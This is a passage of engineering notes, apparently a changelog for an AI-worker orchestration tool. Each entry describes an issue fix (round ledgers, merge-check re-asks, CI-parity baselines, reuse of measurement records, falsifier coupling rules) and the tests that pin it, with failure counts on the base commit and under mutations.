commit installs with no reason and is the one unasked repeat. All 4 fail on the
parent commit; without the path masking, the database-name masking, the
discovery reason, the `new_path` reason or the never-dropped `_INSTALL_PATHS`,
one test each fails.

The run log says the run is working while its commands end (#834): a
held-out discovery reran quiet commands every ~40 s for 1.1 h and the run log
got no line. `tests/test_run_log_progress.py` (4 tests) drives the real
`_run_streaming`, quiet, under a recording run: after five minutes of log
silence two discovery reruns write exactly one line, naming the count since
the log's last line (3), the silence (5.0 min) and the latest command's
label, purpose, `discovery_repeat` reason and exit, and that line resets the
count; a log with a recent line gets none; any `log()` line resets the clock
and the count; nothing recording writes nothing. All 4 fail on origin/main
`e96f674b3`; without the `_note_command_ended` call in `_record_command` 2
fail, without `log()`'s reset 2.

## A round names every target it was handed (#1077)

A delivery re-drive group handed only a red merge check, a solution defect or
an existing test's base-form cases opened in `rounds.ndjson` with `items: {}`,
the final conformer listed only its axes and an acceptance repair round only
its sets, so what drove a round could be read only from the run log.
`tests/test_round_ledger_names_every_target.py` (9 tests) drives the real
target builders through the real `_open_round` / `_close_round` on a real
`State` and reads the events the save appended: a group handed a defect, a
check, a base form and a keep-both swing opens naming all four at `fail`; kept,
it ends with the base form and swing `pass` and the defect and check
`unknown`, a partly restored base form and a voided swing `fail`, a rolled-back
group every target `fail`; a case no measurement read at the end is `unknown`,
never dropped; an acceptance round that fixed one case in a still-failing set
shows exactly that case `fail → pass`, and one ending unmeasured reads its
cases `unknown`; `_final_round_targets` names items, defects, checks and
base forms and reads each but an item on the round's own commit (`unknown`
where it was not read); and
the real `_run_final_conformance` over a real staging worktree, its conformer
stubbed, names round 1's handed defect in its `begin` and reads it `pass` at
its `end`. All 9 fail on origin/main `78d8d7e3e`; with the re-drive's new
kinds removed 4 fail, with the final conformer's round opened on its axes
alone 1, with the acceptance round's case keys emptied 2.

## Every round leaves one begin and one end event (#716)

Re-drive, held-out repair and conformance rounds left their outcome in at
least four state keys and some log lines, with no record of which
measurements a round produced or reused, which it discarded, or what it was
charged and refunded. `tests/test_round_ledger.py` drives the real
`_run_conformance_phase` (a protected-path rollback and a kept round, alone
and over several rounds) and reads `rounds.ndjson`: one `begin` and one
`end` per round, with the outcome, the typed rollback causes, the start and
end trees, and per-item verdict changes. Also pinned: an account pause
followed by a real `State` reload and `_close_interrupted_rounds` ends the
open round `interrupted` with reason `paused: …`; a round opened by
`_mark_redrive_in_flight` and never cleared ends `process_ended`; the resume
branch of `_run_phases` closes interrupted rounds right after
`_validate_resume_state` (AST order); a rollback of an already-kept round is
its own `rollback` event; `_record_round_rollback` refuses an unknown or
empty cause; the delivery re-drive's causes come from the same builder as
its reason words; a `_measure_axes` memo hit is recorded `reused`; and a real
`_run_streaming` under the Landlock shim is recorded `ran` with its exit
code, `discarded` when the round rolls back. Each event is written once and
never ahead of the state: a begin the stream already holds is not appended
again by the next process's save, and one the append never reached (the
process killed between the state write and the append) is appended by the
resumed run's next save; a round run again under its label after a crash is
a second attempt, each `end` naming its own `begin` `seq`; and a verdict
event made while a round targets its item names that round and attempt
(`item:<n>` keys shared with the verdict ledger), an untargeted item none.
On the real acceptance gate, stopped and resumed by
`tests/test_acceptance_round_resume.py`'s harness: a round finished on
resume from its worker's record is one attempt (one `begin`, one `kept`
`end`); one whose record no longer matches staging is redone, its first
attempt ending `interrupted` before the second begins. The real
`_roll_back_round` on a real tree: a rollback to a commit the open round made
records `within_round` and the round still ends `kept`; one to its start ends
it `rolled_back` with the rollback's causes.
With `_ledger_rollback` not marking the open round, the conformer's round not
opened, the resume sweep a no-op, or `_flush_round_events` not skipping the
`seq`s the stream holds, the matching tests fail.

## A round's worker sees the merge checks its commit broke (#745)

A re-drive group or acceptance repair round whose commit turned a gating
merge check red was rolled back whole, though its worker had never been
shown the check's diagnostic: only the ratchet measured the checks, after
the worker ended. `tests/test_round_worker_fixes_its_merge_checks.py` drives
the real `_run_delivery_redrive` and `_run_acceptance_gate` over a real git
repo with real check scripts and real B\* reruns; only `claude_p` (each call
writing the registered transcript a real worker leaves, so its session can be
resumed), the broker cgroup and the host-pressure gate are stubbed. Pinned: a
re-drive worker whose commit broke the typecheck is re-asked once, its own
session resumed (`…-checks1`), with the check, its command and the
compiler's first error line, fixes it, and the group is kept in round 1 with
the ratchet reading the gate's second measurement rather than measuring
again (`test_a_redrive_worker_fixes_the_check_its_commit_broke_in_the_round`);
a check already red at the round's start re-asks nobody
(`test_a_check_already_red_at_the_rounds_start_re_asks_nobody`); a worker
that never fixes it is re-asked `merge_check_reasks` times, each re-ask
resuming the newest session, nothing measured again, and the round still
rolled back named
(`test_a_worker_that_never_fixes_it_is_re_asked_to_the_cap_then_rolled_back`);
an acceptance round that broke the build fixes it on its re-ask and is kept
with one repair round
(`test_an_acceptance_round_fixes_the_build_its_commit_broke_in_the_round`);
the re-drive's same-round follow-up (`_redrive_run_test_change`) is re-asked
the same way and records the gate's measurement of its new head
(`test_a_run_test_follow_up_fixes_the_check_its_commit_broke`); plus the
note's rendering and `_merge_checks_of`'s commit match. On origin/main all
seven fail (the re-drive loses round 1 to round 2, the acceptance round and
the follow-up have no re-ask); with `_merge_check_gate` disabled the five
behaviour tests fail; with only the follow-up's gate call removed, its
test fails; with the ratchet's reuse removed three fail, each on the
measurement the ratchet then repeats.

## The lines a check's fixer is handed are the commit's own (#911)

A round's commit turned a Biome lint gate red on a formatting error, and the
re-ask handed its worker five copies of a `noNonNullAssertion` warning's help
text — the first lines naming "error" in the commit's log, which the start's
passing run printed just as often — under "new with your commit". The real
diagnostic named a file but not the word "error". The worker fixed the wrong
code and the round was rolled back.
`tests/test_ci_reask_lines_are_the_commits.py` drives the real
`_ci_round_regressions` over a real git repo, with a real check script printing
that shape (20 warnings whose positions move with the edit, each followed by
the help text) and real B\* reruns; only the broker cgroup and the
host-pressure gate are stubbed. Pinned: the worker is handed the line naming
the file the commit broke, the error count and the formatter's line, in that
order, and nothing the start printed, and `_ci_broke_text` names that line
(`test_the_worker_is_handed_the_commits_diagnostic_not_the_bases_prose`); a
tool that capped its own output below the diagnostic is handed only what the
commit printed and the start did not, with `MERGE_CHECK_UNLOCATED` after it in
the re-ask and in the re-drive's `control_regression` note
(`test_a_tool_that_hid_its_diagnostic_is_said_plainly`); plus `_ci_new_lines`
over a tree's absolute paths and moved positions, a repeated line's extra
copy, a link, a directory and paths outside the tree, the check's own
directory, and a log identical to the start's. On origin/main all seven fail
(the two behaviour tests on the help text handed as the lines); with the
start's lines not subtracted, five fail.
`tests/test_kept_rounds_keep_merge_checks_green.py`'s pure test of the
selection moved to `_ci_new_lines`.

## The base's merge checks run beside the waves (#830)

DESIGN §9 *The base's merge checks run beside the waves*. On one finished
run, wave 1 waited 45 minutes for the base's merge checks and browser suite,
which nothing in a wave reads. `tests/test_ci_parity_beside_waves.py`
drives the real `phase_execute`, `_capture_ci_parity_baseline`,
`_run_ci_parity_baseline`, `_finish_if_every_fix_absent_on_base` and
`_run_phases`. Stubbed: the subtask settle and integration, the browser
suite's run at the base, and, on the real-git path, only
`tests/test_ci_parity.py`'s stubs, with the check's process held behind an
event. Pinned:
- wave 1's settle runs while the base's suite is still running, reading
  discovery's whole record (`axis_env` value, `discovery` present), and
  after the waves `ci_parity` is the finished baseline (`baseline_done`,
  `base_sha`, the suite viable with its base counts)
  (`test_first_wave_starts_while_the_base_checks_run`);
- the no-work check inside the waves waits for it and its falsifier reads
  the finished browser channel
  (`test_the_no_work_check_waits_for_the_base_checks`);
- a reader cancelled while it waits leaves the baseline running to its
  record (`test_a_cancelled_reader_does_not_cancel_the_base_checks`);
- an error is logged at the reader, nothing saved as done
  (`test_an_error_in_the_base_checks_is_advisory_at_the_reader`), and so is
  one no reader awaited before the waves were left
  (`test_an_error_no_reader_awaited_is_logged_when_the_waves_are_left`);
- real git: a breaking commit to staging while the check is held leaves
  `base_sha` the original HEAD and the build a plain gate with rc 0
  (`test_the_base_commit_is_read_before_staging_moves`); a baseline cancelled
  mid-check removes its `ci-base` tree, is not recorded as done and keeps
  no check
  (`test_cancelling_removes_the_base_tree_and_saves_nothing`);
- a `die` inside a wave cancels the baseline and its teardown runs before
  `_run_phases` is left
  (`test_leaving_the_waves_by_a_stop_cancels_the_base_checks`).

On origin/main the first seven fail, the first because wave 1's settle saw
`baseline_done`; the eighth was added in review. Six mutations each fail
exactly their own test: awaiting the baseline before the waves, or dropping
the wave-end await, fails the first; dropping the await in
`_finish_if_every_fix_absent_on_base`, the no-work test; reading the base
commit inside the task (before #995), the real-git base test; dropping `_run_phases`'
cancel, the stop test; skipping an already-ended task in
`_cancel_ci_parity_baseline`, the unawaited-error test.

## The CI-parity baseline is of the run's recorded cut (#995)

DESIGN §9 *The base's merge checks run beside the waves* (amended
2026-12-09). On one run a stop cut the baseline short after wave 1 was
integrated. The resume took the base commit from staging's moved head and
re-measured every check, about 55 minutes of them, on a tree carrying wave 1.
`tests/test_ci_parity_base_is_the_cut.py` drives the real
`_capture_ci_parity_baseline` and `_run_ci_parity_baseline` with
`tests/test_ci_parity.py`'s real-git harness (only the `ci_checks` worker,
the broker and the host-pressure gate are stubbed). Pinned:
- the cut recorded, then a wave commit that breaks the build: `base_sha` is
  the cut and the build a plain gate with rc 0
  (`test_a_resume_after_a_wave_measures_the_recorded_cut`);
- a wave commit that drops the lint steps from the workflow: the lint check
  is still selected (provenance read at the cut) and gates
  (`test_selection_reads_the_cut_not_a_waves_workflow`);
- a baseline cancelled while its second check runs saves the first in
  `baseline_progress` (rc 0, at the cut); after a wave, the resume runs only
  the unfinished check (`_ci_run` labels exactly `["base-lint"]`), the
  finished record replaces the progress, and its `prepare_sec` is the kept
  first prepare's (a stamped value), never the resume's partial one
  (`test_a_baseline_a_stop_cut_short_keeps_what_it_finished`);
- a kept record under the same id with another argv is run again
  (`test_a_kept_check_whose_argv_changed_runs_again`);
- the browser suite's kept record of the same candidate is taken with no
  tree made; one with another argv is not
  (`test_the_browser_suite_a_stop_kept_is_not_run_again`).

On origin/main the first four fail; the argv test guards the new mechanism
and passes there. Six mutations each fail their own test: the base taken
from staging's head (the first three), selection on staging (the selection
test), no progress read (the resume test), no argv match (the argv test),
no kept suite (the suite test); a resume's partial prepare replacing the
kept `prepare_sec` fails the resume test. The shared `ci_parity_baseline_to_end`
records the cut at staging's HEAD only when a test recorded none, as
`phase_execute` does before the first wave.

## A merge check's run that gives no measurement is no verdict (#815)

`tests/test_ci_unmeasured_is_no_verdict.py` (DESIGN §9 *A merge check's run
that gives no measurement is no verdict*) drives the real
`_capture_ci_parity_baseline`, `_run_ci_parity_final` and
`_ci_round_regressions` with `tests/test_ci_parity.py`'s fixture: real git,
real child processes, only the worker (`claude_p`), the broker cgroup and
the host-pressure gate stubbed. Pinned: a strict form naming a program that
does not exist (traced in the workflow, so provenance passes) really exits
127 at the baseline, is dropped alone with `strict_unmeasured`, never a
ratchet, and the plain check still gates
(`test_a_strict_form_that_cannot_start_at_the_baseline_drops_alone`); a
strict `./lint.sh` that ratchets with a real diagnostic on the base, then
deleted by the run while it adds a new warning in a file it changed, exits
127 on the final tree and is listed in `final.unmeasured` and the
`ci_unmeasured` "Not verified by this run" entry, never `new_diagnostics: []`
(`test_a_ratchet_that_reads_nothing_on_the_final_tree_is_no_verdict`), is a
reason of `_unmeasured_on_shipping_tree` so the run is `unconverged`
(`test_done_does_not_rest_on_a_ratchet_that_read_nothing`), and with the
script kept the same ratchet catches the new warning
(`test_a_measured_ratchet_still_catches_the_new_diagnostic`); a repair round
whose commit reads nothing records the ratchet in `ratchets_unmeasured` and
breaks nothing (`test_a_round_with_an_unmeasured_side_breaks_nothing_and_says_so`);
and `_ci_run_unmeasured`'s value for each shape (ten cases). On origin/main
all 15 fail, and there `_unmeasured_on_shipping_tree` returns nothing, so
the deleted-script run decides `done`. With each part undone alone: the
baseline's drop, 1 fails; `_ci_measure`'s, 3; the final pass's, 2; the
shipping-tree reason, 1; the round's, 1.

## A strict form runs where its plain check runs (#931)

`tests/test_ci_strict_launch_context.py` (DESIGN §9 *A strict form runs
where its plain check runs*) drives the real `_capture_ci_parity_baseline`
and `_run_ci_parity_final` with `tests/test_ci_parity.py`'s fixture (only
`claude_p`, the broker cgroup and the host-pressure gate stubbed) on a
repository whose runner `./run lint` puts its own `bin/` on PATH, so the
bare `mylint src --strict` the worker first types exits 127. Pinned: the
worker is asked once more (sid `ci-checks-strict-lint`, the prompt carrying
the failure, the plain argv and the failed form), its `./run lint --strict`
runs as `base-lint-strict-2`, exits 1 with the base's real diagnostic, and
ratchets — `base.strict_first` records the bare form — and the warning the
run adds on the final tree is `new_diagnostics`
(`test_a_strict_form_that_cannot_launch_is_respelled_and_measures`); a
second form that cannot launch either is dropped (`strict_unmeasured`) and
listed by `_ci_strict_dropped_lines` under "Regression checks the run could
not settle" with both forms tried
(`test_a_respelling_that_cannot_launch_either_drops_and_is_listed`); a
respelling that fails provenance is never run and its problem is recorded
and listed (`test_a_respelling_that_fails_provenance_is_never_run`); the
same form again is refused (`test_the_same_form_again_is_refused`); a
check red at the baseline, which gates on nothing, is not listed
(`test_a_check_that_gates_on_nothing_is_not_listed`); and
`_ci_run_could_not_launch` for eight shapes (a timeout, a kill and a
skipped run are not launch failures). #815's
`test_a_strict_form_that_cannot_start_at_the_baseline_drops_alone` now
passes through the respelling too: its stub answers the same form, which is
refused, so the strict form still drops alone. On origin/main all 13 fail.
With the respelling disabled, the four real-path tests fail; with the PR
line unwired, the listing test fails; listing a check that gates on nothing,
the red-at-baseline test fails.

## One record per merge check and commit (#828)

A required item whose command is a gating merge check's argv ran that check
on the shipped commit, and the final CI pass then ran it again on the same
commit in a fresh checkout: the item's run was kept only in the item's memo,
and the final pass read a commit's record only when it held every gating
check green. `tests/test_ci_one_record_per_check_and_commit.py` drives the
real `_passing_command_verdict` → `_passing_command_run` → `_ci_run` →
`_ci_remember` and the real `_run_ci_parity_final` → `_ci_measure`; only
`_run_contained` (recording each argv, returning its exit code), the kept
checkouts, the install, the head and diff reads and the B\* confirm are
stubbed. Pinned: an item's run of a check's argv is kept in
`ci_parity.measured` as that check's result, `by: "item-commands"`
(`test_an_items_run_of_a_checks_argv_is_that_checks_record`); every check
recorded green makes no checkout and runs nothing, the final results read
from the record
(`test_every_check_recorded_green_makes_no_checkout_and_runs_nothing`); a
missing first check runs alone and the rest are read
(`test_a_missing_first_check_runs_alone_and_the_rest_are_read`); a missing
last check runs after every check recorded before it
(`test_a_missing_last_check_runs_after_every_check_recorded_before_it`); a
recorded red gate is measured in the tree B\* reruns
(`test_a_recorded_red_gate_is_measured_in_the_tree_b_star_reruns`); a
gate-only result never stands for the same check's diagnostic ratchet
(`test_a_gate_only_result_never_stands_for_a_checks_ratchet_half`); and a
later measurement keeps the commit's other results
(`test_a_later_measurement_keeps_the_commits_other_results`); and a
ratchet's recorded `strict_unmeasured` is read as no verdict, never run
again (`test_a_ratchets_recorded_no_measurement_is_read_never_run_again`).
All eight fail on origin/main. Each code change undone alone fails some:
the item run not recorded 3, the record replaced instead of merged 3, a
result held whatever parts it carries 1, every check run when one must 2, a
recorded red gate read 1, only the last missing check run 2, a recorded
`strict_unmeasured` not holding its ratchet 1.

## A command's result on a commit is one record, whoever ran it (#975)

A validation subtask's settle by execution ran `lint:fix`, `tsc --noEmit` and
`build` green on its commit. The delivery gate then ran all three again on the
same commit for required items whose whole content was "this command passes".
The cause: settle-exec neither read the commit's record nor wrote to it, and an
item command that no merge check runs was kept only in the item's memo.
`tests/test_command_result_one_record.py` drives the real discovery,
base-health baseline, CI-parity baseline, `_settle_by_execution` and
`_passing_command_verdict` on the #678 harness (`tests/test_axis_ci_env.py`:
real git, real child processes; only `claude_p`, `_cgroup_create` and
`resolve_blt` are stubbed). Pinned: a settle's pass of a check's argv and of a
command no check runs is read by the item commands on its commit, with
`_passing_command_run` never called
(`test_a_settles_pass_is_read_by_the_item_commands_on_its_commit`); the
converse order runs no settle command (`attempts: 0`, `read_from:
"item-commands"`,
`test_an_item_commands_run_is_read_by_a_settle_on_its_commit`); a failed
settle keeps nothing and the item still runs
(`test_a_settle_that_failed_keeps_nothing_and_the_item_still_runs`); a kept
pass that rewrote tracked files is run again by the settle, which fails on what
it changed (`test_a_kept_pass_that_rewrote_tracked_files_is_run_by_the_settle`);
the key
is the check in the check's environment, and otherwise the argv and its
environment (`test_the_key_carries_the_check_or_the_argv_and_its_environment`);
and a shell string is its words only when the shell adds nothing
(`test_a_shell_string_is_its_words_only_when_the_shell_adds_nothing`). On
origin/main all 6 fail. With settle-exec's write removed, the first test
fails; with its read removed, the second fails; with the read's `dirty`
condition removed, the tracked-files test fails.
`tests/test_settle_exec_ci_env.py::test_a_verify_argv_a_merge_check_runs_takes_its_environment`
now settles on a commit past the base, because the baseline's green build on
the base is read rather than run.

## A test file's run on a tree is one measurement of its cases (#1106)

A subtask's pre/post `tests` axis ran its test files on a committed tree
keeping only the exit status, so the run-written cases' head side and a
re-drive's dropped-case check ran the same files on the same tree again to
read each case's status. `tests/test_case_record_one_measurement.py` drives
the real `_measure_axes`, `_run_written_case_base_status`,
`_capture_failing_test_ids` and `_redrive_dropped_cases` over real git and
a real pytest, on `tests/test_run_written_case_base_status.py`'s `World`;
only `_run_streaming` is wrapped, to list which commands ran, and it runs
each. Pinned: after a `tests` axis asked for no failing IDs (its result
still gains none), the head side runs no `<label>-cases-ids` command and
the statuses are the expected `fails` / `passes` / `not_run`
(`test_the_cases_side_reads_the_axis_run_of_the_same_tree`); only the files
the tree has no run of are run
(`test_only_the_files_the_tree_has_no_run_of_are_run`); what a reader reads
equals a fresh run's cases, files and passes
(`test_a_recorded_read_equals_a_run`); another tree is measured again
(`test_another_tree_is_measured_again`); a caller that does not read the
record runs (`test_a_rerun_is_never_served_from_the_record`); and a
re-drive's own-form check reads its round's run while the start form still
runs in its sandbox
(`test_a_redrive_reads_the_commits_own_form_from_its_round_run`). On
origin/main 4 of the 6 fail. With the record read disabled, the same 4 fail;
with the `tests` axis's report request limited to failing-ids axes again,
the same 4 fail.

## A saved probe's result on a commit is measured once (#850)

`tests/test_probe_result_reuse.py` (DESIGN §8 *A saved probe's result on a
commit is measured once*) drives the real `_redrive_probe_flips` over real
git and the run's own repository, with the real kept checkouts, installs
and B\* (`_confirm_new_failures`); only the probe's runner
(`_capture_failing_test_ids`) and the assertion reader are stubbed, and
every assertion is on which side's run happened, by its label. Pinned: a
start the round measured passing (the real `_saved_probe_rerun_verdict` on
a set result with `sha` and `passing_cases`) is not run again by the watch
(`test_a_start_the_round_measured_passing_is_not_run_again`); a set pass
whose report does not list the case as passed records nothing, so the
start is measured (`test_a_set_pass_that_did_not_run_the_case_is_no_reading`);
a watched probe's commit this round is the next round's start, read from
the record, the same call again runs nothing and another probe's bytes run
again (`test_the_next_rounds_watch_reads_this_rounds_commit`); a final tree
the falsifier's B\* settled failing is served inside B\*, which runs its
pairs' start side alone (`test_a_final_tree_b_star_settled_failing_runs_only_the_start`);
a commit side with one reading is still re-run by B\*, and what B\* settles
is recorded (`test_a_single_reading_is_still_confirmed_by_b_star`); and the
real `_falsifier_gates` over a real pytest run records its confirmed case
settled failing on the commit
(`test_a_confirmed_sample_records_its_case_settled_failing`). On origin/main
5 of the 6 fail (the skipped-case one passes there by design). With the
record lookup undone, 4 fail; with B\*'s serving of a settled side undone,
2. `tests/test_acceptance_gate.py`'s three exact set results now assert the
commit measured and each file's passing cases.

## A finished judgment of a tree is kept with that tree

`tests/test_judgment_kept_per_tree.py` (DESIGN §9 *A finished judgment of a
tree is kept with that tree*, #856). Real git, a real run repository, the real
first review, final conformance and re-decisions; only `claude_p` is stubbed,
counting `pr_reviewer` and `conformer` calls. Tree A is re-decided with two
defects (the pass's `_final` has one, so the test can tell which record the
outcome read); tree B's review is made and its re-decision crashes. Pinned: at
B, `_final_defects_record` returns A's finished record, not `_final`, and the
outcome states its 2 defects as of tree A
(`test_a_crash_never_displaces_a_finished_judgment`); after a rollback to A,
neither the review nor the re-decision runs, A's records are back in the
slots every reader reads, and the same holds after a JSON round-trip of
`state.json` (`test_a_return_to_a_decided_tree_makes_neither_judgment_again`);
a defect handed since re-decides A (one conformer call, no review) and the
finished result supersedes the kept one
(`test_a_defect_handed_since_decides_the_tree_again`); and a crash of that
same-tree re-decision keeps A's earlier finished judgment as what the outcome
reads (`test_a_crash_deciding_the_same_tree_again_keeps_its_finished_judgment`).
All four fail on origin/main. Each code change undone alone fails some:
`_final_defects_record` ignoring the kept records 2, the re-decision not
looking them up 1, the review not put back 3, a crashed re-decision of the
same tree superseding its kept finished one 1.

## A probe written with the repository's own harness is not coupled (#929)

`tests/test_falsifier_harness_coupling.py` (DESIGN §8 *Code decides whether a
falsifier demonstrated anything*), 20 tests, on the real code path:
- `test_the_base_harness_is_read_from_imports_not_names`: over a real git
  repository, `_coupling_base_harness` at the base is exactly the shared double
  `src/page-fake.ts` (no harness path shape, imported by two tests) and the
  helper only it imports; a module production imports is not in it; a double
  the run added is in the final commit's set and not the base's; no base is
  the empty set.
- `test_an_evaluation_of_what_the_code_handed_over_is_behaviour`, 11 cases of
  one TS probe through the real facts script in the held-out sandbox, each
  pinning `(evals, runtime_evals)`: a fake driver handed to the shared double,
  a fake that serialises a passed function, a fake class building
  `vm.Script(s)` and a `vi.fn` wrapper are `runtime_evals`; the probe calling
  its own driver, a helper it calls, a source file's text, a literal, `vm`
  passed as a value, a probe constant joined to the script and a fake no code
  receives stay `evals`; `vm_import` is gone.
- `test_the_issues_probe_is_not_coupled`: the issue's probe, real facts, real
  policy, with the base: `{"coupled": False, "reasons": []}`; without a base:
  `R3 makeFakePage from src/page-fake.ts`.
- `test_a_source_file_evaluation_is_still_coupled`: `R1 readFileSync(…)` and
  `R2 runInNewContext`.
- `test_r3_reads_harness_from_the_base`, 4 cases: a production module's
  test-only export and the run's own double stay coupled; the base's double is
  not (its helper's case is a value pin that passes either way).
- `test_a_probe_driving_through_the_bases_double_is_confirmed`, 2 cases:
  `_falsifier_gates` on a probe confirmed under B\* for real (facts stubbed to
  the issue's): through the base's double it is confirmed; through the run's
  own, refused with `R3 makeLate from src/late-fake.ts`.

On origin/main 19 of the 20 fail (the run's-own-double gate case is refused
on both). Undone alone: `runtimeCode` always false fails 5; the base-harness
skip removed fails 3; `_falsifier_gates` passing `base=None` fails the
base's-double gate case. Existing call sites gained `base=None` (their subject
is another rule), and `TestCouplingPolicy::test_each_rule` now pins `R2 vm`
from `evals` and that `runtime_evals` alone is not coupled.
`tests/test_falsifier_benched_prompt.py` lists the discard sentence as a
listed edit (DESIGN §8 *What ships is what was measured*, item 10).

## A probe loading the module the code under test wrote is not coupled (#997)

`tests/test_falsifier_generated_module_load.py` (DESIGN §8 *Loading a module
the exercised code wrote is behaviour*), 13 tests, on the real code path:
- `test_a_computed_load_is_listed_with_its_path`, 4 cases of one TS probe
  through the real facts script in the held-out sandbox: a computed
  `import()` of the generator's per-process output, of a tracked source
  through a template, from a fresh directory, and a computed `require()`;
  each has `evals == []` and its `loads` entry pinned (`fn`, `lits`,
  `fresh`).
- `test_a_load_is_judged_by_where_it_leads`, 6 cases, real facts and the real
  policy over a real repository: the generator's output with the confirm runs
  having written it and a fresh directory's module are not coupled; the same
  load with nothing written (`R2 dynamic_import_nonliteral` /
  `R2 require_nonliteral`) and a tracked source through a template are.
- `test_a_module_the_probe_itself_writes_is_still_coupled`: another case of
  the probe's file writes the loaded path.
- `test_a_probe_loading_what_its_runs_wrote_is_confirmed` /
  `test_a_probe_loading_the_trees_source_is_not_confirmed`: `_falsifier_gates`
  on a probe confirmed under B\* whose confirm runs really write
  `out/schema.ts` (facts stubbed to a load of that path, or of the tracked
  `gen.py`).

On origin/main's code 8 of the 13 fail; the 5 that pass are the 4 cases main
already couples and the written-load gate case, whose stubbed `loads` main's
policy never reads. Undone: loads
always coupled fails 4; loads never coupled fails 5.

## Every base-tree reader has the reader's verbs (#961)

The reader verbs (`git grep`, `git ls-files`, `sed -n`, `awk`, `sort`,
`cut`) and the tree reader's hook were granted only to the satisfied probe
and the delivery judge; six other base-tree readers stayed on a narrower
list, and the no-work judge was refused `git grep ... HEAD` while verifying
the classifier's already-satisfied claim. There is now one base-tree list.
`tests/test_no_work_judge.py::test_the_judge_may_run_the_search_its_claimant_may`
drives the real `phase_classification_gate` (only `claude_p` stubbed),
builds the reader payload from the grant it hands the judge and decides the
issue's compound read (`git status`, `grep -rn`, `sed -n`, `git grep -l -i
<sym> HEAD -- <dir>`) in a real repository with `_base_tree_git_denial` and
`_reader_command_granted`: granted, not denied, while `git grep` of
`HEAD~1` stays denied. Red on origin/main with the issue's message; red
again with the judge's grant cut back before `git grep` (mutation).
`tests/test_tree_reader_tools.py::test_there_is_one_base_tree_list` holds
that no other module `*_TOOLS` list grants `git show HEAD:**`.

## A merge check's verdict reaches the final conformer (#956)

The final pass measured only the build, lint and test axes, so a new warning
the plain lint exits 0 on was first compared with the base after delivery
detection and fixed only by a delivery re-drive round.
`tests/test_final_conformance_merge_checks.py` builds the real CI-parity
baseline of `tests/test_ci_parity.py` (a toy linter whose strict form
ratchets per diagnostic: plain gate, diagnostic ratchet), commits a new
warning, and drives the real `_run_final_conformance` → `_run_ci_parity_final`
→ `_ci_measure`; only `_measure_axes` (every axis green) and the conformer
(`claude_p`) are stubbed. Pinned: round 0's prompt carries the check's id,
`why`, strict command and the new diagnostic (`src/a.txt: lint/style WARN
fresh`); a round that fixes it ends the loop with `ci_parity.final` of the
commit the pass left and `unmet == []`, and the post-detection
`_run_ci_parity_final` on that unmoved commit measures nothing (`_ci_measure`
raises if called); a round that leaves it red is followed by a round told
again; with no red check the prompt has no section. All three fail on
`origin/main`; dropping the loop's `not ci_unmet` exit term fails one, and
dropping the round-start measurement fails two.

## An existing test's base-form verdict reaches the final conformer (#1078)

The base-form check of the existing tests first ran after the final
conformance, the acceptance gate and delivery detection, so a pinned case a
wave broke by editing the existing test was restored only by a delivery
re-drive round. `tests/test_final_conformance_base_form.py` (4 tests) uses
`tests/test_existing_behaviour_base_form.py`'s `World` (real git, a real
confined pytest, real B*): a wave changes `lib.spend` and edits
`tests/test_cases.py` to match, and the real `_run_final_conformance` runs the
real `_check_existing_behaviour` → `_base_form_regressions`; only
`_measure_axes` (every axis green) and `claude_p` (the conformer; the
task-contradiction judge answers both can hold) are stubbed. Pinned: round
0's prompt carries the section header, ``- tests/test_cases.py — original:
`git show <base>:tests/test_cases.py` `` and the case with `assert 2 == 5`; a
round that restores the code ends the loop, `existing_behaviour` is of the
tree the pass left with `changed == []`, and the post-detection
`_check_existing_behaviour` on that unmoved tree measures nothing
(`_base_form_regressions` raises if called); a round that leaves the case
broken is followed by a round told again; an existing test only added to
gives no section; and a record taken without an unchanged file a later
call's test-ID diff names (`also`) is measured again with it, then reused.
All four fail on `origin/main`. Mutations: dropping the loop's `not
base_form` exit term fails 1, dropping the round-start check 2, dropping the
`also` reuse key 1, dropping the prompt section 2. Two harnesses that model
`_run_phases`' order after the final pass now include its shipping-tree
`_check_existing_behaviour`, which they had left out:
`tests/test_defect_standing_from_shipped_tree.py`'s `_finalize_tail` (also
used by `test_defect_rollback_is_no_verdict.py`,
`test_redecided_defects_are_redriven.py`,
`test_shipped_review_findings_are_never_scoped_out.py` and the four
`test_standing_defect_*.py` files) and
`tests/test_shipping_tree_is_committed.py`'s `_phase5`. Without it the final
pass's record of an earlier tree read as "run in their base form on another
tree than the one that ships".

## A prompt's stated empty forms match its schema (#974)

The set auditor's prompt said to leave unused quotes "as empty strings" while
`SCHEMAS["set_auditor"]` types `test_quote` and `prod_quote` as `{file, quote}`
objects, so the CLI rejected the first submission of four of six audit
sessions in one run. `tests/test_prompt_empty_forms_match_schema.py` (7
tests) pairs every prompt with its schema (stem in `SCHEMAS`, plus every
`_load_prompt("<name>")` passed a constant `schema_key=`), resolves each empty
form a prompt states to its field and validates the value against that
field's schema with `jsonschema` (37 statements resolve on the branch, 0
rejected). The set auditor's four quotes are pinned by value:
`{"file": "", "quote": ""}` for `test_quote`/`prod_quote`, `""` for
`task_quote`/`failure_quote`. Five parametrized cases pin the resolution
(nearest field before the form, list-item lead, "non-empty" ignored). Red on
`origin/main`'s prompt (the set-auditor test); changing `test_quote`'s stated
form to `""` reddens both rule tests (mutation). A statement naming no field
is not checked.

## A final-conformer round's held-out break is rolled back before the next round (#1023)

The final conformer's held-out check ran only after the whole pass, from the
acceptance gate, which rolled back to the first breaking round's start and
took every later round with it (run b15-1009: rounds 1 and 2, ~1h42m, thrown
away). `tests/test_final_conformer_held_out_flip.py` (5 tests) drives the
real `_run_final_conformance` and `_run_acceptance_gate` on real git and real
pytest held-out sets; only the conformer and repair (`claude_p`), the
build/lint/test axes, B* reruns and the set audit are stubbed, and every held-out
evaluation is recorded by label and commit. Pinned by value: round 0 breaking
sets 2-5 is rolled back on its own commit (`round_rollbacks` row with reason,
`broke_heldout_case`, `pre_sha` the start, `post_sha` round 0's commit), its
post-measurement never runs (axis labels `["final-pre", "final-post"]` for the
whole pass), round 1's commit has the pass's start as its parent and its file
reaches the gate; evaluations are exactly `conformer-start`, `conformer-r0`,
`conformer-r1`, and the gate's `initial` is round 1's verdict taken from the
record (no `gate-initial` evaluation). A harmless round is kept; only a
breaking round 1 goes, to round 0's commit, whose verdict is not measured again;
no sets, or no committing round, evaluates nothing.
`tests/test_settled_bring_back.py::test_the_final_conformer_held_out_rollback_writes_ahead`
pins that the reset's target is on disk as `rewind` when the reset runs. Three
of the five fail on the base commit; disabling the rollback (`if False and
broken`) fails two.

## A test-outcome part answers no checklist entry, in the asking as in the vote (#1046)

The entry-by-entry asking (`_sample_entries`) counted an entry answered by a
part typed `test_outcome`, which the screen (`_drop_test_outcome_parts`) then
